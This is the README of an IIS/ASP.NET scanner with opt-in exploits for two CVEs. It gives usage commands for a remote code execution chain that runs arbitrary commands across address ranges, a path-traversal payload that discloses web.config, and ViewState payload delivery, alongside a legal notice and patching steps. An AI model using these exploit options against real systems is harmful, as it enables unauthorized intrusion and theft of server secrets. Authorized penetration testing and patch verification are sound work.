# nemesscan

[Türkçe](README.tr.md)

> **Read the legal notice before use.** nemesscan may be used only on systems
> for which you hold prior written authorization. Responsibility for the use,
> for every command sent, and for any resulting damage rests entirely with the
> operator — the person who runs the tool — and not with the author.

nemesscan looks for Microsoft IIS and for ASP.NET Framework on IIS. By default it sends only `GET /` and no exploit request.

`--poc enable` adds an opt-in check for `CVE-2026-142748`. On an endpoint that looks like IIS with ASP.NET Framework it sends the request chain for that CVE, runs `whoami` on the target, and reads the account name back. A host is listed as `affected` only when a complete account name returns. Add `--cmd "<command>"` to run another command instead and print its output per host. Nothing is sent unless `--poc enable` is on. This is an exploit request: use it only on systems you own or are written-authorized to test.

`CVE-2026-142748` is counted when IIS and ASP.NET Framework markers are both present. `CVE-2026-105519` is counted when Microsoft IIS itself is identified. Both counts are exposure candidates, not confirmed findings. Headers do not show whether the 2026-12-08 .NET Framework update or the 2026-12-10 Windows update is installed. `X-AspNet-Version` is the CLR family, not a patch level.

## Legal notice

**This notice is a condition of use.** It applies to every person and organization that downloads, copies, builds, runs, or distributes nemesscan.

### 1. Authorized use is mandatory

nemesscan may be used only on systems for which you hold prior written authorization from the system owner. Written authorization should identify the systems, address ranges and ports in scope, the permitted test window, and the actions that are allowed — including whether the `--poc enable` exploit chain may be sent — and should be signed by someone with authority to grant it.

An IP address is not permission. A reachable port, an open service, a product banner, a DNS entry, or a "public" host is not permission. Authorization for one scope does not extend to another. The usual forms are a signed penetration-test contract, an engagement letter, a rules-of-engagement document, or a published bug-bounty scope that covers the exact target.

If you cannot produce a document that covers the target, you do not have authorization.

### 2. Prohibited use

Never use nemesscan to:

- access, probe, scan, or attack any system you are not authorized to test;
- read, copy, alter, delete, or exfiltrate data you are not authorized to access;
- degrade, disrupt, or deny service to any system, or interrupt a production workload;
- test a system you merely assume to be yours without verifying ownership — shared hosting, cloud accounts, reseller spaces, and managed services usually belong to someone else;
- support any criminal, retaliatory, or destructive purpose;
- conceal your identity, forge a source address, or route traffic through a third party to avoid attribution.

### 3. `--poc enable` is an exploit, not a check

`--poc enable` sends a real exploit chain for `CVE-2026-142748`, and `--poc enable --cmd` runs an arbitrary command on the target. On an unprepared, unpatched, or production system this can recycle an application pool, leave error records, trigger an EDR or SOC alert, or be handled as a live intrusion. Only use it where your written authorization explicitly permits exploitation of this CVE, and prefer `--poc enable` without `--cmd` because the fixed `whoami` check proves execution without changing data.

### 4. Responsibility rests entirely with the operator

The operator is the natural or legal person who runs nemesscan. The operator is solely and fully responsible for:

- obtaining authorization, reading it, and staying inside its scope;
- every request sent, every command executed or attempted, and its result;
- any direct or indirect damage, including data loss, corrupted state, service interruption, downtime cost, disclosed information, and third-party claims;
- compliance with all applicable law in the operator's jurisdiction and in the target's jurisdiction;
- compliance with contractual duties such as confidentiality, data-processing terms, and notification duties towards the system owner or a regulator;
- collecting, storing, transmitting, and deleting target output — account names, command output, host details — under the applicable data-protection law.

The author and copyright holder is not the operator. The author does not choose the targets, does not direct the use, does not receive the results, and has no control over what the operator does with the software. Responsibility for the use of nemesscan belongs to the person who uses it, not to the person who wrote it.

The operator agrees to indemnify and hold harmless the author and copyright holder against any claim, demand, action, loss, or cost — including reasonable legal fees — arising from the operator's use, misuse, or distribution of this software or from the operator's breach of this notice.

### 5. No warranty

nemesscan is provided "as is", without any express or implied warranty, including merchantability, fitness for a particular purpose, accuracy, and non-infringement.

Results can be wrong in both directions. Response headers do not prove which updates are installed, so a counted host may already be patched. A `--poc enable` run can fail on a vulnerable host because the landing page list does not cover that build, because the webroot is not on the `C:` drive, because `targetFramework` is 4.6.2 or later, or because a filter blocks the request. A failed check does not prove a host is safe. Do not base a security decision, a compliance statement, or a legal conclusion on this tool alone.

### 6. Limitation of liability

To the maximum extent permitted by applicable law, the author and copyright holder are not liable for any direct, indirect, incidental, special, consequential, or punitive damage, nor for lost profits, lost data, business interruption, reputational harm, or legal costs, arising from the use, misuse, inability to use, or distribution of this software, even if advised of the possibility of such damage.

Where liability cannot be excluded by law, it is limited to the amount the operator actually paid for this software, which is zero.

### 7. Criminal and civil exposure

Unauthorized access to a computer system, and interference with a system or its data, is a criminal offence in most jurisdictions. Examples include the U.S. Computer Fraud and Abuse Act, the U.K. Computer Misuse Act 1990, and, in Türkiye, Articles 243 and 244 of the Turkish Criminal Code (TCK 5237). Civil claims, injunctions, damages, and contractual penalties can follow in addition. "I was only scanning", "the port was open", and "I did not know the scope" are not defences.

nemesscan is not a certification, an audit opinion, or a legal assessment. Reporting a finding does not transfer responsibility to the author.

### 8. Acceptance

Downloading, copying, building, running, or distributing nemesscan means you have read this notice, understood it, and accepted it in full. If any part is unacceptable to you, or if you cannot confirm that your use is authorized, do not use the software and delete every copy you hold.

## Findings

| CVE | Counted when | Update the headers cannot show |
| --- | --- | --- |
| CVE-2026-142748 | Microsoft IIS and ASP.NET Framework are both present | .NET Framework security update from 2026-12-08 |
| CVE-2026-105519 | Microsoft IIS is identified, with or without ASP.NET Framework | Windows security update from 2026-12-10 |

`Microsoft-HTTPAPI` and ASP.NET Core without IIS are not counted. A count is an exposure candidate. The scanner does not mark a host confirmed. `--assume-confirmed` is a test-only switch that counts exposure candidates as confirmed; it does not prove that an update is missing. `affected` is separate: it is filled only by a completed `--poc enable` check.

## Closing a finding

An exposure candidate means the product was seen. It does not prove the security update is missing. Header evidence never fills `confirmed` or `affected`: `confirmed` is only filled by `--assume-confirmed`, and `affected` only by a completed `--poc enable` check. To be sure, check the update record on that server. The detection file is the list of servers to check; an `affected` row tells you the code execution was proven there, not which update is missing.

Install both updates. One does not replace the other.

1. For CVE-2026-142748, install the .NET Framework security update from 2026-12-08 on each server that hosts ASP.NET Framework. The package depends on the Windows version. Look it up in the [Microsoft Security Update Guide](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2026-142748).
2. For CVE-2026-105519, install the Windows security update from 2026-12-10 on every identified IIS server. That Windows update does not include the .NET Framework update. The package for each Windows version is in the [Security Update Guide entry for CVE-2026-105519](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2026-105519).
3. Restart the server after the updates are installed. Restarting IIS or recycling an application pool does not finish the update. If both updates are installed first, one restart covers both.
4. On that server, confirm the packages are installed and the restart completed. Use Windows Update history, Microsoft's guidance for listing installed .NET Framework updates, or Microsoft Defender Vulnerability Management. `X-AspNet-Version` and the `Server` header are not patch levels.

Start with internet-facing IIS servers and servers that host sensitive applications. Microsoft's deployment notes are in the [customer guidance for CVE-2026-105519](https://www.microsoft.com/en-us/msrc/blog/2026/12/customer-guidance-for-the-out-of-band-iis-security-update-cve-2026-105519) and the [Defender guidance for both CVEs](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/).

A server is closed for these two CVEs when both applicable updates are installed and the restart has completed. If either update is missing, or the server has not restarted since the install, treat it as still exposed.

If a classic ASP.NET server may already have been compromised, the update does not remove access gained with a stolen machine key. Follow Microsoft's guidance for replacing those keys.

## Developer

Cuma KURT <cumakurt@gmail.com>

- https://github.com/cumakurt/nemesscan
- https://www.linkedin.com/in/cuma-kurt-34414917/

## License

Copyright (C) 2026 Cuma KURT

nemesscan is free software under the GNU Affero General Public License, version 3 or any later version. The full text is in [LICENSE](LICENSE).

The license grants rights to this software only. It does not grant permission to test any system, and it does not replace the authorization described in the legal notice above. Permission to test a system must come from that system's owner and is separate from this license.

## Install

Go 1.22 or newer is required. `make install` compiles `./nemesscan` in this directory. It does not copy the binary anywhere else.

1. Install Go, then check the version:

```sh
go version
```

On Debian or Kali:

```sh
sudo apt install golang-go
```

The distribution package must be Go 1.22 or newer. When it is older, install the official toolchain from [go.dev/dl](https://go.dev/dl/) instead.

2. Enter the project directory, the one that contains the `Makefile`:

```sh
cd /path/to/nemes
```

3. Build the binary in that directory:

```sh
make install
```

4. Check that the program starts:

```sh
./nemesscan --help
```

Run it from this directory as `./nemesscan`, or add the directory to `PATH`.

## Usage

### Basic scanning

```sh
# Single host (default ports: 80,443,8080)
./nemesscan --target 192.0.2.10

# CIDR range
./nemesscan --target 192.0.2.0/24

# Hostname / URL (URL keeps its own port and sends Host/SNI)
./nemesscan --target www.example.com
./nemesscan --target http://www.example.com
./nemesscan --target https://www.example.com
./nemesscan --target https://www.example.com/app

# File input + custom ports/ranges
./nemesscan -f targets.txt --port 80,443,8080,8443,8000-8010

# JSON / JSONL output
./nemesscan --target 192.0.2.10 --json
./nemesscan --target 192.0.2.10 --jsonl
```

### PoC verification (authorized testing only)

```sh
# Enable all built-in PoCs automatically (CVE-2026-142748 + CVE-2026-105519)
./nemesscan --target 192.0.2.10 --poc enable

# Select only CVE-2026-105519 disclosure probe
./nemesscan --target 192.0.2.10 --poc 105519

# Select only CVE-2026-142748 RCE verification
./nemesscan --target 192.0.2.10 --poc 142748

# Select both explicitly
./nemesscan --target 192.0.2.10 --poc 142748,105519
```

### CVE-2026-105519 (IIS path-equivalence source disclosure)

```sh
# Default automatic probe (tries web.config disclosure)
./nemesscan --target https://iis.example --poc 105519

# Probe a specific protected file
./nemesscan --target https://iis.example --poc 105519 --poc-105519-file web.config

# Probe multiple files (stops on first confirmed/preflight-passed result)
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-file connectionstrings.config

# Strict confirmation with expected SHA-256 (upstream-style proof)
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-sha256 <64-hex-sha256-of-web.config>

# Safe ViewState preflight (no gadget payload sent)
# If web.config is disclosed and contains a literal machineKey, this checks
# whether a captured __VIEWSTATE passes the legacy SHA1 MAC preflight.
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-viewstate-page /viewstate.aspx

# Explicit RCE payload delivery (authorized testing only, execution unconfirmed)
# Requires a passed preflight and a command with an observable side effect.
./nemesscan --target https://iis.example --poc 105519 \
  --poc-105519-file web.config \
  --poc-105519-viewstate-page /viewstate.aspx \
  --poc-105519-rce \
  --poc-105519-exe "C:\\Windows\\System32\\cmd.exe" \
  --poc-105519-args "/c whoami > C:\\Windows\\Temp\\cve-2026-105519-marker.txt"
```

### CVE-2026-142748 (ASP.NET Framework RCE chain)

```sh
# Fixed whoami verification (default)
./nemesscan --target 192.0.2.10 --poc 142748

# Run a custom command and print stdout/stderr per host
./nemesscan --target 192.0.2.10 --poc 142748 --cmd "whoami /all"

# Tune landing/base-path/traversal for non-default targets
./nemesscan --target https://app.example --poc 142748 \
  --base-path /owa/auth \
  --dots 12 \
  --max-segment 260 \
  --read-retries 5

# Use a custom WinSxS landing list
./nemesscan --target 192.0.2.10 --poc 142748 --winsxs-file ./winsxs.txt
```

### Operational examples

```sh
# Save PoC audit trail (JSONL, no secret key material)
./nemesscan --target 192.0.2.0/24 --poc all --audit-log ./poc-audit.jsonl

# Resume-safe scan state (default). Use --fresh to discard previous progress.
./nemesscan --file targets.txt --poc all
./nemesscan --file targets.txt --poc all --fresh

# Test/lab assumption mode (headers only, NOT proof of missing patch)
./nemesscan --target 192.0.2.10 --assume-confirmed
```

A target is an IP address, a CIDR prefix, a hostname, or an `http://` / `https://` URL. A file has one target per line. Blank lines and lines starting with `#` are ignored.

- **IP address or CIDR prefix**: scans the default ports (or `--port`).
- **Hostname** such as `www.example.com`: resolved with DNS, every returned address is scanned on the default ports (or `--port`). The hostname is sent in the `Host` header and TLS SNI.
- **`http://host` or `https://host` URL**: resolved with DNS and scans only that port — `80` for `http://`, `443` for `https://`, or the explicit port in the URL (`https://host:8443`). `--port` does not add ports to that target. The path and query are ignored. The hostname is sent in the `Host` header and TLS SNI.
- **`host:port`** without a scheme: scans only that port on the resolved address.

A hostname that does not resolve is an error.

IPv4 prefixes are walked instead of stored. Every address in a prefix is scanned, including the network and broadcast addresses. `0.0.0.0/0` is rejected because it is the entire IPv4 address space. An IPv6 prefix is expanded in memory and is limited to 65536 addresses.

## Resume interrupted scans

While a scan runs, it saves its progress to `.nemesscan-state-<id>.json` in the current directory. The id is a short hash of the targets, ports, and the options that change results — `--assume-confirmed`, `--poc`, `--cmd`, `--base-path`, `--dots`, `--max-segment`, and the landing list. Timeouts and `--concurrency` are not part of the id, so tuning them keeps the progress.

If the scan is stopped with Ctrl+C, terminated, or crashes, run the same command again. It prints a line like this on stderr and continues:

```text
resuming: 5/6 jobs already done
```

The endpoints that finished are skipped, and the rest are scanned. Detections, counts, and `affected` results from before the stop are kept and appear in the final report and files. The stop still exits with 130, and the state file is kept for the next run.

If the saved file is corrupt or from another version, the scanner prints a warning and starts from the beginning instead of using it.

When a scan finishes, the state file is removed and the next run starts fresh. `--fresh` removes the saved state and starts over at any time; it also clears a state file left by an abandoned scan so the next run does not resume it. A scan with different targets or result-shaping flags uses a different state file, so it starts its own scan; old unfinished state files are not deleted automatically, remove `.nemesscan-state-*.json` when you no longer need them. Do not run two scans with the same arguments at the same time: both would write the same state file.

The state file can contain target addresses, account names, and command output, and is created with owner-only permissions. Delete it if the scan is abandoned and the data should not remain on disk.

## Options

| Option | Meaning |
| --- | --- |
| `--target`, `-t` | IP address, CIDR prefix, hostname, or http(s) URL. Repeatable. |
| `--file`, `-f` | Target file. |
| `--port` | Ports or ranges for IP, CIDR, and plain hostname targets. Default `80,443,8080`. Replaces that list. At most 128 ports. A URL or `host:port` target keeps its own port. |
| `--connect-timeout` | TCP connect timeout. Default `2s` (100ms–30s). |
| `--timeout` | HTTP request timeout for the fingerprint and the PoC requests. Default `5s` (100ms–60s). |
| `--concurrency` | Workers for the connect pool and for the fingerprint pool. Default 256, maximum 512. |
| `--json` | Write the machine-readable report to stdout. |
| `--jsonl` | Write one JSON object per result line to stdout. |
| `--open-only` | Kept for compatibility. The text report already omits per-port lines. |
| `--assume-confirmed` | Count every exposure candidate as confirmed. Test and lab runs only; headers do not prove the update is missing. |
| `--fresh` | Ignore and remove saved progress, then start the scan from the beginning. |
| `--poc` | PoC selector: `enable`/`all` (all built-in checks), `none`, or comma list (`142748`, `105519`). Off by default. |
| `--cmd` | Command to run instead of `whoami` for CVE-2026-142748. Requires `--poc enable`/`142748`/`all`. Its stdout and stderr are printed per host. |
| `--winsxs` | WinSxS landing directory name or page path, repeatable. Replaces the embedded list. |
| `--winsxs-file` | Read landing candidates from a file instead of the embedded list. |
| `--base-path` | Application virtual directory, for example `/owa/auth`. Default `/`. |
| `--dots` | Number of `...` traversal segments. Default 8; raise it for a deep webroot. |
| `--max-segment` | http.sys `UrlSegmentMaxLength`. Default 260; raise it only if the target changed that registry value. |
| `--read-retries` | Read-back attempts per landing page. Default 3 (1–10). |
| `--poc-105519-file` | Protected file to probe for CVE-2026-105519 (repeatable). Default: `web.config`. |
| `--poc-105519-sha256` | Expected SHA-256 of the protected file for strict CVE-2026-105519 disclosure confirmation. |
| `--poc-105519-viewstate-page` | Optional ASP.NET page path for safe legacy ViewState MAC preflight (no gadget payload). |
| `--poc-105519-rce` | Explicit mode: after a passed preflight, POST a signed ViewState payload. Requires `--poc-105519-viewstate-page` and `--poc-105519-exe`; execution must be verified by side effect. |
| `--poc-105519-exe` | Executable for `--poc-105519-rce` (authorized testing only). |
| `--poc-105519-args` | Arguments for `--poc-105519-rce`. |
| `--audit-log` | Append JSONL audit records for PoC actions to this file. |

Ports 443 and 8443 try HTTPS first. Other ports try HTTP, then HTTPS. Redirects are not followed. By default only `GET /` is sent; `--poc enable` adds the two verification requests described below. Connections are direct. TLS certificate checks are disabled because targets are often IP addresses or self-signed servers; for hostname targets the name is still sent for SNI and the `Host` header.

### PoC check and command execution

`--poc` is off by default. `--poc enable`/`--poc all` runs built-in checks automatically; you can also select `142748`, `105519`, or a comma list.

**CVE-2026-142748 (IIS + ASP.NET Framework):** sends the request chain, runs `whoami` (or `--cmd`) and reads output back. Without `--cmd`, a host is `affected` only when a complete account name returns. With `--cmd`, a host is `affected` when the read-back completes.

**CVE-2026-105519 (IIS):** sends the path-equivalence disclosure probe (`/(X(A))/<file>.js/ssssss/..?\\..\\\?rid=...`). By default it probes `web.config` (`--poc-105519-file` repeatable). If `--poc-105519-sha256` is set, confirmation requires an exact body hash match; otherwise disclosure is confirmed when the crafted response returns ASP.NET config content that direct access did not. Optional `--poc-105519-viewstate-page` runs a safe legacy ViewState MAC preflight (no gadget payload). `--poc-105519-rce` is explicit and only posts a signed payload after a passed preflight; execution must be verified by side effect.

When both apply, 142748 is tried first and 105519 is attempted automatically if 142748 does not confirm. PoC actions can be appended to `--audit-log` (JSONL, no secret key material).

`--cmd` prints one block per host, so the result is readable even on a terminal:

```text
== 192.0.2.10:80  cmd: whoami /all
nt authority\system
--- stderr ---
```

#### .NET version coverage

The chain needs an existing ASP.NET page that compiles as VB, and the only reliable one is a DCS-compressed `aspnet_webadmin\default.aspx` inside `C:\Windows\WinSxS`. Its directory name ends in a content hash that cannot be derived offline, and every .NET Framework build has its own. The scanner therefore walks a candidate list and stops at the first page that compiles.

The embedded list has 51 entries covering .NET Framework 2.0 through 4.8.1 on Windows 7 through Windows 11 and Windows Server 2008 R2 through 2025, including ARM64. In-box builds come first, offline-installer builds last, so a common target stops early. You normally do not need to touch it. Three cases need a change:

- **The build is not in the list.** Get the name from the target with `dir C:\Windows\WinSxS\*aspnet_webadmin* /b` and pass it with `--winsxs`, or put it in a file and pass `--winsxs-file`.
- **The webroot is nested deeply.** Raise `--dots`; each `...` climbs one directory level.
- **`UrlSegmentMaxLength` was raised on the target.** Raise `--max-segment` to match.

A directory that exists is not automatically usable: an uncompressed C# page fails to compile as VB and produces a 500. A usable page starts with `DCS\x01`; `--winsxs-file` entries are tried in order, so put the confirmed ones first.

If every candidate returns 404, the traversal did not land: check that the webroot is on the `C:` drive, and that the .NET Framework build matches a listed entry. A 400 at every candidate usually means `targetFramework >= 4.6.2`, where `...` is no longer treated as `..`, and the vulnerability does not apply.

On a walked prefix every matching endpoint receives the check, so a large range means many exploit requests. Point `--target` at specific hosts when you only need to confirm a few.

A failed check does not change the exit code; a finished scan still exits 0.

## Output

On a terminal, the summary and the progress stay on one line. The line is updated in place.

A finished scan lists only `confirmed` addresses on the line. This scanner does not confirm either finding from headers, so that list stays empty unless `--assume-confirmed` is set. With that switch every exposure candidate is listed as `confirmed (assumed)`.

The `affected` field and list exist only with `--poc enable`. Without it, neither the line nor the JSON report contains an `affected` value. With it, a host appears as `192.0.2.10:80 affected whoami=<account>` only when the verification returned a complete account name; a failed check stays out of `affected`. Verified hosts are listed before any `confirmed` entry, and `--assume-confirmed` does not change them:

```text
nemesscan  ... confirmed 1  affected 1  192.0.2.10:80 affected whoami=nt authority\system  192.0.2.10:80 confirmed (assumed)
```

The line shows separate counts for `CVE-2026-142748` and `CVE-2026-105519`.

When an exposure candidate is found, its IP, port, CVE ids, and response details are written to `nemesscan-detected-YYYYMMDD-HHMMSS-<pid>.txt`. The absolute path is printed on the next line, under the status line. The file name carries the local timestamp, and the file header repeats it. Those rows are not confirmed findings. With `--assume-confirmed` they are marked `confirmed (assumed)`, and the header says the confirmation is an assumption from that switch. Automatic text reports retain only the PoC status. They omit account names, commands, command output, and PoC error details.

On Unix, the program creates new report files with owner-only permissions (`0600`). If a file already exists at the report path, creation fails and the existing file stays intact. These protections do not cover older reports or redirected standard output. Terminal and JSON output can contain sensitive data. The cancellation status line omits account names.

The program writes each text report to a temporary file in the same directory. After a successful write and close, it creates the final name using a hard link. Filesystems without hard link support produce an error. A forced shutdown can leave a `.nemesscan-*.tmp` file behind.

Ctrl+C stops the scan and keeps exposure candidates found so far. Each kept address is labeled `exposure_candidate` and the CVE ids that matched, for example `CVE-2026-142748,CVE-2026-105519`.

- Up to 10 addresses stay on the line.
- More than 10 are written to `nemesscan-detected-*.txt`, and the path is printed on the next line.

That file is not a list of confirmed findings. With `--poc enable`, if more than 10 hosts were verified, that list is written to `nemesscan-affected-*.txt` without account names. That file is written only for a finished scan; a scan stopped with Ctrl+C keeps the detection list instead.

The JSON field `cancelled` is `true` when Ctrl+C or SIGTERM interrupted the run and `false` on normal completion. The `full_results` field describes which records were retained. Check both `cancelled` and the exit code to determine whether the run completed successfully.

`--json` includes every port record for a small scan. For a walked prefix it keeps the counts and the exposure candidates, not every closed port.

`resumed` is true when the run continued from saved progress. With `--poc enable` the JSON report adds `poc` and `exploit_probe` at the top level, `poc_command` when `--cmd` was used, `counts.affected` when at least one host was affected, and per record `poc` with the value `verified`, `executed`, or `failed`. An affected record also carries `affected: true`, `poc_command`, and `poc_output` with the stdout; `poc_stderr` appears when the command wrote to stderr. `affected` is omitted, not empty, when nothing was affected. `exploit_probe` is true when at least one check request left the scanner.

Color is used only on a terminal. Output stays plain when `NO_COLOR` is set or `TERM=dumb`.

## Exit codes

| Code | Meaning |
| --- | --- |
| 0 | The scan finished, or help was requested. |
| 1 | A runtime, file, or output error. Output errors take precedence over cancellation. |
| 2 | A bad command line. |
| 130 | The scan stopped on Ctrl+C or SIGTERM. |
